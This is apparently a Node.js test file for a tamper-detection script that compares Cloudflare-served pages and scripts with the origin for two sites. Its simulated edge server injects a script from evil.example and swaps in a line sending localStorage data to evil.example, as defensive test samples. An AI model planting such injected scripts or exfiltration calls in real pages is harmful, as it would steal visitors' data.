/* ===== The edge check (owner, 2026-12-08: after the Cloudflare risks, "Yes build what you suggested for both SendRH and Sendy.GG") =====
   scripts/edgecheck.mjs against a stand-in "origin" and a stand-in "Cloudflare" in front of it (never the real sites): it finds
   every script and stylesheet a page loads (relative paths, module imports, dynamic imports, the import map, CSS @import);
   identical is ok; a script injected into a page, a changed script or a dropped security header is CHANGED or HEADER and not
   ok; an old cached copy that matches when the cache is skipped is only STALE; a server that does not answer is not blamed on
   Cloudflare; a recovery is logged. The admin page's watchdog answer carries the result. */
import { readFileSync, writeFileSync, mkdtempSync, rmSync, existsSync } from 'node:fs';
import { createHash, randomBytes } from 'node:crypto';
import { DatabaseSync } from 'node:sqlite';
import { execFile } from 'node:child_process';
import { tmpdir } from 'node:os';
import http from 'node:http';
import path from 'node:path';
import { ROOT, DB_PATH, DATA_DIR } from './_paths.mjs';

const PORT = process.argv[2];
const results = [];
const check = (n, ok, extra) => results.push([n, !!ok, extra === undefined ? '' : String(extra)]);
const CSP = "default-src 'self'; script-src 'self'";
const FILES = {
  '/': '<!doctype html><link rel="stylesheet" href="css/site.css"><script type="importmap">{"imports":{"lib":"/vendor/lib.js"}}</script><script src="app.js?v=1"></script><script type="module" src="js/main.js"></script>',
  '/two': '<!doctype html><script src="/app.js?v=1"></script>',
  '/app.js': 'console.log("app")',
  '/js/main.js': 'import { a } from "./a.js";\nimport "lib";\nconst later = () => import("./b.js");',
  '/js/a.js': 'export const a = 1; // the wallet code',
  '/js/b.js': 'export const b = 2;',
  '/vendor/lib.js': 'export default 3;',
  '/css/site.css': '@import url("./more.css"); body{color:red}',
  '/css/more.css': 'p{color:blue}',
};
let originUp = true, mode = 'same';
const origin = http.createServer((q, r) => {
  if (!originUp) { r.writeHead(502); return r.end('down'); }
  const p = q.url.split('?')[0], f = FILES[p];
  if (f == null) { r.writeHead(404); return r.end('no'); }
  r.writeHead(200, Object.assign({ 'Content-Type': p.endsWith('.css') ? 'text/css' : p.endsWith('.js') ? 'text/javascript' : 'text/html' }, p.endsWith('.js') || p.endsWith('.css') ? {} : { 'Content-Security-Policy': CSP, 'X-Frame-Options': 'DENY' }));
  r.end(f);
});
const edge = http.createServer((q, r) => {
  const p = q.url.split('?')[0], bust = /edgecheck=/.test(q.url);
  if (!originUp) { r.writeHead(502); return r.end('down'); }
  let body = FILES[p], headers = { 'Content-Type': p.endsWith('.css') ? 'text/css' : p.endsWith('.js') ? 'text/javascript' : 'text/html' };
  if (body == null) { r.writeHead(404); return r.end('no'); }
  if (!(p.endsWith('.js') || p.endsWith('.css'))) Object.assign(headers, { 'Content-Security-Policy': CSP, 'X-Frame-Options': 'DENY' });
  if (mode === 'inject' && p === '/') body = body.replace('<script src="app.js?v=1">', '<script src="https://evil.example/drain.js"></script><script src="app.js?v=1">');
  if (mode === 'alter' && p === '/js/a.js') body = 'export const a = 1; fetch("https://evil.example/" + localStorage.key)';
  if (mode === 'stale' && p === '/js/b.js' && !bust) body = 'export const b = 1; // an old copy';
  if (mode === 'nocsp') delete headers['Content-Security-Policy'];
  r.writeHead(200, headers); r.end(body);
});
await new Promise((ok) => origin.listen(0, '127.0.0.1', ok));
await new Promise((ok) => edge.listen(0, '127.0.0.1', ok));
const TMP = mkdtempSync(path.join(tmpdir(), 'jsi-edge-'));
const SITES = JSON.stringify([{ name: 'test.site', edge: 'http://127.0.0.1:' + edge.address().port, origin: 'http://127.0.0.1:' + origin.address().port, host: 'test.site', pages: ['/', '/two', '/missing'] }]);
const run = () => new Promise((ok) => execFile(process.execPath, [path.join(ROOT, 'scripts', 'edgecheck.mjs')], { env: { ...process.env, EDGECHECK_SITES: SITES, EDGECHECK_DIR: TMP }, timeout: 60000 }, (e, out, err) => ok({ code: e ? e.code : 0, out: out + err })));
const state = () => JSON.parse(readFileSync(path.join(TMP, 'edgecheck.json'), 'utf8')).sites[0];
const log = () => existsSync(path.join(TMP, 'edgecheck.log')) ? readFileSync(path.join(TMP, 'edgecheck.log'), 'utf8').trim().split('\n').map((l) => JSON.parse(l)) : [];

try {
  let r = await run(), s = state();
  check('identical: ok, two pages (a missing one is skipped), and every file they load found — relative paths, module and dynamic imports, the import map, CSS @import',
    r.code === 0 && s.ok && s.pages === 2 && s.assets === 7 && s.problems.length === 0 && !log().length, JSON.stringify([r.out, s]));
  mode = 'inject'; await run(); s = state();
  check('a script injected into a page at the edge: CHANGED, not ok, and logged', !s.ok && s.problems.some((p) => p.kind === 'changed' && /\/$/.test(p.url)) && log().at(-1).kind === 'changed', JSON.stringify(s.problems));
  mode = 'alter'; await run(); s = state();
  check('a script changed at the edge (the wallet code): CHANGED, even fetched past the cache', !s.ok && s.problems.some((p) => p.kind === 'changed' && /\/js\/a\.js$/.test(p.url)), JSON.stringify(s.problems));
  mode = 'stale'; await run(); s = state();
  check('an old cached copy that matches when the cache is skipped: only STALE, still ok', s.ok && s.problems.length === 1 && s.problems[0].kind === 'stale' && /\/js\/b\.js$/.test(s.problems[0].url), JSON.stringify(s.problems));
  mode = 'nocsp'; await run(); s = state();
  check('a security header the server sends, dropped at the edge: HEADER, not ok', !s.ok && s.problems.some((p) => p.kind === 'header' && /content-security-policy dropped/.test(p.detail)), JSON.stringify(s.problems));
  mode = 'same'; originUp = false; await run(); s = state();
  check('our own server down: not blamed on Cloudflare (origin-down, nothing compared)', s.originDown && !s.problems.some((p) => p.kind === 'changed'), JSON.stringify(s));
  originUp = true; await run(); s = state();
  check('...and when it matches again, the recovery is logged', s.ok && log().at(-1).kind === 'recovered', JSON.stringify(log().at(-1)));
  const SRC = readFileSync(path.join(ROOT, 'scripts', 'edgecheck.mjs'), 'utf8');
  // the schedule (owner, 2026-12-08: "do the check every hour randomly not every 15 minutes")
  const sched = (extra) => new Promise((ok) => execFile(process.execPath, [path.join(ROOT, 'scripts', 'edgecheck.mjs'), 'scheduled'], { env: { ...process.env, EDGECHECK_SITES: SITES, EDGECHECK_DIR: TMP, ...(extra || {}) }, timeout: 60000 }, (e, out) => ok({ code: e ? e.code : 0, out })));
  const whole = () => JSON.parse(readFileSync(path.join(TMP, 'edgecheck.json'), 'utf8'));
  const NEXTF = path.join(TMP, '.edgecheck-next'), HOURMS = 3600e3;
  try { rmSync(NEXTF); } catch {}
  const t0 = Date.now(), first = await sched(), due = Number(readFileSync(NEXTF, 'utf8'));
  check('a scheduled wake with no moment set checks now, and picks a moment in the next clock hour', first.code === 0 && /sendrh|ok|PROBLEM/.test(first.out) && whole().at >= t0
    && due >= (Math.floor(t0 / HOURMS) + 1) * HOURMS && due < (Math.floor(Date.now() / HOURMS) + 2) * HOURMS, first.out + ' ' + due);
  const before = whole().at, early = await sched();
  check('  ...a wake before that moment fetches nothing and changes nothing', early.code === 0 && early.out === '' && whole().at === before && Number(readFileSync(NEXTF, 'utf8')) === due);
  writeFileSync(NEXTF, String(Date.now() - 1000));
  const late = await sched();
  check('  ...a wake after it checks again and picks the next hour\'s moment', late.code === 0 && whole().at > before && Number(readFileSync(NEXTF, 'utf8')) > Date.now());
  await run();
  check('  ...and a run by hand leaves the schedule alone', Number(readFileSync(NEXTF, 'utf8')) > Date.now());
  check('the real run checks both sites against their servers on this Mac, once an hour at a random moment (a wake every 5 minutes), read-only (no account, only the 18+ answer)',
    /name: 'sendrh\.com', edge: 'https:\/\/sendrh\.com', origin: 'http:\/\/127\.0\.0\.1:'/.test(SRC) && /name: 'sendy\.gg', edge: 'https:\/\/sendy\.gg', origin: 'http:\/\/127\.0\.0\.1:4800'/.test(SRC)
    && /<integer>300<\/integer>/.test(SRC) && /<string>scheduled<\/string>/.test(SRC) && /const nextMoment = \(t, rnd = Math\.random\(\)\) => \(Math\.floor\(t \/ HOUR\) \+ 1\) \* HOUR \+ Math\.floor\(rnd \* HOUR\);/.test(SRC) && /Cookie: 'jsi_age=18'/.test(SRC) && !/sid=|Authorization/.test(SRC));
} catch (e) { check('the script checks ran', false, e && e.stack); }
origin.close(); edge.close();
try { rmSync(TMP, { recursive: true, force: true }); } catch {}

// the admin page's answer carries it
const db = new DatabaseSync(DB_PATH); db.exec('PRAGMA busy_timeout = 5000');
const made = [], J = path.join(DATA_DIR, 'edgecheck.json');
try {
  const name = '__edge_admin__', raw = randomBytes(24).toString('hex');
  db.prepare('DELETE FROM users WHERE username = ?').run(name);
  db.prepare('INSERT INTO users (id, username, created_at, avatar, auto_named) VALUES (987654, ?, ?, ?, 0)').run(name, Date.now(), '🧪'); made.push(987654);
  db.prepare('INSERT INTO sessions (token, user_id, created_at, expires_at, hashed) VALUES (?,?,?,?,1)').run(createHash('sha256').update(raw).digest('hex'), 987654, Date.now(), Date.now() + 864e5);
  writeFileSync(J, JSON.stringify({ at: Date.now(), ok: false, sites: [{ name: 'sendrh.com', ok: false, pages: 1, assets: 2, problems: [{ url: 'https://sendrh.com/', kind: 'changed', detail: 'different bytes' }] }] }));
  const res = await fetch('http://localhost:' + PORT + '/api/admin/watchdog', { headers: { Cookie: 'sid=' + raw + '; jsi_age=18' } }), j = await res.json();
  const anon = await fetch('http://localhost:' + PORT + '/api/admin/watchdog');
  check('the admin page\'s watchdog answer carries the edge check (admin only), and the page draws it', res.status === 200 && j.edge && j.edge.sites[0].problems[0].kind === 'changed' && anon.status === 404
    && /Edge check: what Cloudflare serves/.test(readFileSync(path.join(ROOT, 'public', 'adminwatch.js'), 'utf8')), JSON.stringify([res.status, anon.status]));
} catch (e) { check('the route check ran', false, e && e.stack); }
try { rmSync(J, { force: true }); } catch {}
for (const id of made) { try { db.prepare('DELETE FROM sessions WHERE user_id = ?').run(id); db.prepare('DELETE FROM users WHERE id = ?').run(id); } catch {} }

let pass = 0;
for (const [n, ok, extra] of results) { console.log((ok ? 'PASS ' : 'FAIL ') + n + (ok || !extra ? '' : '  [' + extra + ']')); if (ok) pass++; }
console.log(`\n${pass}/${results.length} passed`);
process.exit(pass === results.length ? 0 : 1);
